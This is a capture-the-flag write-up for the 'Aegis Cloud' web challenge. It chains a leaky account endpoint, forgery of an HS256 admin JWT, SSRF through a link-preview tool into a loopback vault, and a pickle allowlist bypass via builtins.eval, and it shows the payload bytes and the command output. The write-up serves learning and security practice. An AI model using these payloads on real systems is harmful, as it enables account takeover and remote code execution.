---
title: "Aegis Cloud"
ctf: "RAIJIN CTF 2026"
category: "Web"
difficulty: "Hard"
points: "300"
author: "Zeraxis (player zshrc)"
challenge_author: "kuroshiro"
source: "https://raijin-ctf-2026-writeups.pages.dev/writeups/aegis-cloud"
---

# Aegis Cloud

[Read this on the live site](https://raijin-ctf-2026-writeups.pages.dev/writeups/aegis-cloud) · [All write-ups](https://raijin-ctf-2026-writeups.pages.dev/#index)

## Challenge Overview

Aegis Cloud is the compliance platform for vendors, auditors and platform operators, and it is very careful. Sessions are signed, API tokens are signed, every call is authorised against a role claim, and the internal services are only reachable from inside. But the platform runs a documentation page for its own API, and that page is honest about what it is. The account you were given belongs to a vendor representative at Northwind Logistics.

Original challenge description:

> Ok so aegis security (pretend startup energy) spun up their "enterprise cloud platform" for us to break. graybox, you get one boring user account and then you're on your own. Username: jordan.lee@northwind.io Password: Summer2024!

`Author: kuroshiro`

**What was provided:** The Aegis Cloud console, its API documentation, and a vendor account `jordan.lee@northwind.io` / `Summer2024!`.

## Initial Analysis

The hints that pointed the way:

- The API documentation is written for integrators. Read the section on account lookup and the note underneath it.

- The API token is an HS256 JWT and the server looks the signing key up by the subject claim. Where would that key come from?

- The admin console has a link preview tool, and the vault is on the loopback interface, so something has to fetch it for you.

The API documentation was the first thing I read and it admits the regression in plain text, ticket number included. That said the first bug is an authorization bug, and it said where the useful secret was: the user records carry the recovery keys, and the API token is signed with them.

## Methodology

The documentation of the platform admitted its own regression, so the first step was to read it. The account lookup endpoint then handed me every recovery key on the instance, and because the API token is HS256 signed with the user's own key, I could mint an admin token offline. From the admin console the link preview tool gave me SSRF into the loopback vault, the vault described its own job runner, and the job runner turned out to unpickle with a class allowlist that includes builtins.eval.

- An HS256 JWT is header, payload and signature, and the signature is HMAC-SHA256 over the first two parts with a shared secret. If the server picks the secret by the subject claim, then knowing a user's key lets you mint a token for that user, and for another user if you know their key.

- A cookie based session and a bearer token can coexist on the same request, and the framework does not always merge them. When a cookie is present it may win over the header, which turns a valid admin token into a confusing 403.

- A server side request forgery is a fetch the server performs on your behalf. A link preview feature is a classic carrier, because it is supposed to fetch a URL you give it and show you what came back.

- A pickle is a stack machine, and GLOBAL is the opcode that resolves a module and a class name. A restricted unpickler intercepts that opcode and allows a fixed set of names, so the allowed set is the whole security boundary.

- CPython writes the GLOBAL opcode differently depending on the protocol version. At protocol 2 the builtins module is spelled the Python 2 way, __builtin__, while the server allowlist may be keyed on the Python 3 spelling, and that one character difference is the difference between a rejection and an execution.

## Exploitation / Solution

### Step 1: The leaky endpoint the documentation admits to

GET /api/v1/docs documents the account lookup endpoint and then says in as many words that it was supposed to be restricted to platform admins, that a regression in v1.4.2 loosened the check, and that it is tracked as AEGIS-SEC-1040. It returns the full account record including the recovery key, and it needs any valid token, not an admin one. Logging in as jordan.lee at Northwind Logistics and asking for the user list hands me every recovery key on the instance.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 step2.py
POST /login  jordan.lee@northwind.io / Summer2024!  -> 302, session cookie
GET  /api/v1/auth/token                    -> HS256 JWT
uid=1 jordan.lee@northwind.io   user       2KP766AULpnJeF7-RwkUkjFPVTF3bW8D
uid=2 maria.santos@northwind.io  manager    myEALRWXaYq0zuW_B07xntdUGO8NyE-x
uid=3 derek.park@aegis-security.io  admin   AegisCloud-2019
uid=4 lena.voss@aegis-security.io  superadmin Vxl_sF7kev39w__jhw6bTB54N8CENp0u
uid=5 marcus.hale@meridian.io    user       aDLhFbYAo8UWl-khMRjsmopTm1x5aoG9Dau6cliUBkY
uid=9 ops-bot@aegis-security.io   bot        aDLhFbYAo8UWl-khMRjsmopTm1x5aoG9Dau6cliUBkY
```

### Step 2: Mint an admin token offline

The token the server hands out is a plain HS256 JWT, and its signature is HMAC-SHA256 over the header and the payload with the signing key. The server looks that key up by the sub claim, and for derek.park the key is AegisCloud-2019. So I can build the header and the payload myself, set the role to admin, and sign it with that key. The result is a valid admin token, which I verified offline by reproducing the exact signature the server had issued to jordan.lee. One warning: the admin endpoints answer 403 when a session cookie is also present, because the cookie wins over the bearer header, so the admin client must not carry a cookie at all.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 step3.py
[+] forged admin token, signed with the recovery key of derek.park
    {"iss":"aegis-cloud","sub":"3","email":"derek.park@aegis-security.io",
     "role":"admin","iat":...,"exp":...}
[!] use a cookie-less client: a session cookie overrides the Bearer header
    -> /api/v1/admin/users  403 with cookie, 200 without
```

### Step 3: The admin surface and the real flag

With the admin token the admin endpoints open up: users, secrets, config, audit and a link preview tool. The secrets and config endpoints each carry a flag value, and those are decoys, the flag validator rejects them. The interesting one is the link preview, because it fetches a URL the server chooses to fetch. The admin console also states that the vault microservice listens on 127.0.0.1:9998 while the web app sits on 0.0.0.0:9999, so the vault is only reachable from inside.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 step3.py
GET /api/v1/admin/users    -> 200
GET /api/v1/admin/secrets  -> 200 {flag: flag{293a4b...}, vault_token: ...}
GET /api/v1/admin/config   -> 200 {flag: flag{18293a...}, vault_admin_token: ...}
[!] both flags are decoys, the validator says ok:false
POST /api/v1/admin/url-preview?url=...   <- the server fetches it for you
[+] admin console: web app 0.0.0.0:9999, vault 127.0.0.1:9998
```

### Step 4: The vault on the loopback interface

The preview endpoint takes the URL as a query parameter and has to be percent encoded completely, because an unescaped ampersand breaks the application's own query parsing and the request turns into a nonsense manifest error. The vault answers on its root without a token by telling us it needs one, and with the token it hands over the whole service description: manifests are signed with HMAC-SHA256 under aegis-job-signing-key-2024, they are pickles of protocol 2 or newer, and a restricted unpickler enforces a class allowlist. Custom headers are not forwarded by the preview tool, so the token only works as a query parameter.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 step10.py
[+] GET http://127.0.0.1:9998/?token=aegis-internal-vault-2024
{"service":"aegis-vault","version":"1.4.2","region":"loopback",
 "components":{"jobs":"ok","kv":"ok"},
 "endpoints":{"jobs_run":{"path":"/jobs/run",
     "params":"manifest=<base64 pickle>, sig=<hmac-sha256-hex>",
     "key":"aegis-job-signing-key-2024","max_bytes":4096}},
 "job_signing":{"algorithm":"HMAC-SHA256","encoding":"base64(payload).hex_hmac",
                    "key":"aegis-job-signing-key-2024"}}
[!] the preview tool does not forward custom headers, tokens go in the query string
```

### Step 5: Mapping the class allowlist

The runner returns the repr of whatever it unpickles, so a callable that returns a string hands the answer straight back. The allowlist is the whole security boundary, so I probed it: builtins.eval, builtins.getattr, builtins.dict, builtins.list, builtins.set, builtins.frozenset, builtins.tuple, collections.OrderedDict, datetime.datetime and datetime.timedelta are allowed. Everything else is refused with a forbidden class error, including os.system, subprocess.check_output, builtins.exec, builtins.open and copyreg._reconstructor.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 step19.py
builtins.eval          ALLOWED   {"detail":"eval expected at least 1 argument"}
builtins.getattr       ALLOWED   {"detail":"getattr expected at least 2 arguments"}
builtins.dict          ALLOWED   {"kind":"raw","ok":true,"value":"{}"}
builtins.list          ALLOWED   ...
collections.OrderedDict ALLOWED  ...
datetime.datetime      ALLOWED   ...
os.system              forbidden {"detail":"forbidden class: os.system"}
subprocess.check_output forbidden {"detail":"forbidden class: subprocess.check_output"}
builtins.exec          forbidden {"detail":"forbidden class: builtins.exec"}
copyreg._reconstructor  forbidden {"detail":"forbidden class: copyreg._reconstructor"}
```

### Step 6: The trap that cost the most time

My first payload was built with pickle.dumps and it was rejected with forbidden class __builtin__.eval. The allowlist key is builtins.eval, but CPython writes the GLOBAL opcode of a protocol 2 pickle as the Python 2 spelling of the builtins module, __builtin__, so the name the server saw was never on the list. Hand writing the GLOBAL bytes as cbuiltins, newline, eval, newline fixed it. While I was at it I compared every string encoding and the base64, the BINSTRING and the Python 2 STRING form all work, while protocol 0 is refused outright.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 -c "import pickle;print(repr(pickle.dumps(E(),protocol=2)[:40]))"
b"\x80\x02c__builtin__\neval\nq\x00X\x1e\x00\x00\x00open('/etc/aegis/flag')..."
                 ^^^^^^^^^ the Python 2 spelling, not on the allowlist
$ python3 step25.py
proto2_binunicode      -> 200 {"kind":"raw","ok":true,"value":"'RAIJIN{615e...}\n'"}
proto2_binstring      -> 200 ok
proto2_py2string      -> 200 ok
proto4_stackglobal    -> 200 ok
py2name (__builtin__)  -> 400 forbidden class: __builtin__.eval
proto0                -> 400 manifest must be pickle protocol >=2
```

### Step 7: The payload and the flag

The manifest is a protocol 2 pickle with one GLOBAL for builtins.eval and one string argument, signed with the job key and base64 encoded into the query string. The argument is a file read, and the runner prints the repr of the result, so the flag comes back inside the preview body. The file is the only thing in /etc/aegis, it is 45 bytes including the newline, and the runner executes as the aegis user with uid 999.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 step26.py
open('/etc/aegis/flag').read()
    -> 'RAIJIN{615e709e-4751-434a-be29-855b90968676}\n'
__import__('os').listdir('/etc/aegis')
    -> ['flag']
__import__('os').popen('id').read()
    -> 'uid=999(aegis) gid=999(aegis) groups=999(aegis)\n'
$ python3 step25.py
[+] raw = b"\x80\x02cbuiltins\neval\n(X<len>open('/etc/aegis/flag').read()tR."
[+] sig = HMAC-SHA256('aegis-job-signing-key-2024', raw)
[+] GET http://127.0.0.1:9998/jobs/run?manifest=<b64>&sig=<hex>
```

## Flag

```
RAIJIN{615e709e-4751-434a-be29-855b90968676}
```

## Lessons Learned

- Read the documentation of the platform you are attacking. This one described its own regression, and that was the whole first gate.

- If the signing key of a token can be looked up per user, then knowing one user's key lets you mint any other user's token.

- Check which credential wins when two are present. A session cookie that overrides the bearer header turns a valid admin token into a misleading 403.

- Percent encode the whole URL of an SSRF target. One stray ampersand turns the request into a manifest error that looks like the wrong bug.

- A restricted unpickler is a name allowlist, so the exact spelling of the module matters. CPython writes builtins as __builtin__ in protocol 2 pickles, and that cost me the longest hour of the challenge.

- **Alternative approaches:** The admin endpoints also expose secrets and config with flag values, but those are decoys and the flag validator rejects them. Reading the flag file through the vault was the only path that produced a real flag.

- The full exploit script is not reproduced here, the commands above are the path that produced the flag.

## References

- Python 3 with urllib for the API calls, and a cookie-less client for the forged admin token

- hmac and hashlib for the JWT and the job signature

- A raw pickle builder, because the standard library writes the builtins module the Python 2 way

- An allowlist sweep that probed roughly 180 class names through the vault and classified the answers

- RFC 7519 for the HS256 JSON Web Token format

- Python pickle protocol 2 and the GLOBAL opcode

- The challenge hint that the house trusts its own clients

---
